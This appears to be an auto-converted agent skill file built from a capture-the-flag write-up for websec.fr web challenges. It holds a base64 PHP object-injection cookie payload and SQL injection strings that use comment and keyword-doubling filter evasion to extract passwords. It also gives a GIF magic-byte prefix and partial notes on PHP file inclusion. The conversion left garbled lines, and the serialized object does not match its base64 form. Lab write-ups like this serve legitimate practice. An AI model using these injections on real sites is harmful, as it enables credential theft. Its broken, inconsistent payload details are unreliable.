---
id: challenge-websec-fr-d2b790
name: websec fr
description: There is a PHP object injection vulnerability in the leet_hax0r cookie. We first create a malicious serialized object: O:3:"SQL":1:{s:5:"query";s:49:"SELECT password as username FROM users WHERE id=1";} Then we base64 encode it and set it as the cookie: TzozOiJTUUwiOjE6e3M6NToicXVlcnkiO3M6Mzc6IlNFTEVDVCBwYXNzd29yZCBGUk9NIHVzZXJzIFdIRVJFIGlkPTEiO30= After refreshing the page, we get the flag: <REDACTED_FLAG>
category: web
triggers: [websec fr, general, unknown, websec]
tools: [file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-obsidian-dd6f963eced2
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# websec fr

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-obsidian-dd6f963eced2.json` (`TECH-BA3636A41FBC718F`)
**Source validation:** `imported`

## When to use

- websec fr
- general
- Unknown

## Steps

### 1. level01

Payload Response Documented artifact: <REDACTED_FLAG>

**Expected:** 1/**/union/**/select/**/null,password/**/from/**/users/**/limit/**/2,1;-- Other User Details:

### 2. level02

Payload Response Documented artifact: <REDACTED_FLAG>

**Expected:** 1/**/uniunionon/**/selselectect/**/null,password/**/frfromom/**/users;--

### 3. level08

Flag: <REDACTED_FLAG>

```bash
GIF89a1
```

### 4. level25

TBD Source Php wrappers won't work since we are required to put "flag" in the value for the parameter. Tried this attack but got 414 Request-URI Too Large. Documented artifact: $v) if (stripos($v, 'flag') !== false) die('You are not allowed to get the flag, sorry :/'); include $_GET['page'] . '.txt'; ?>

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
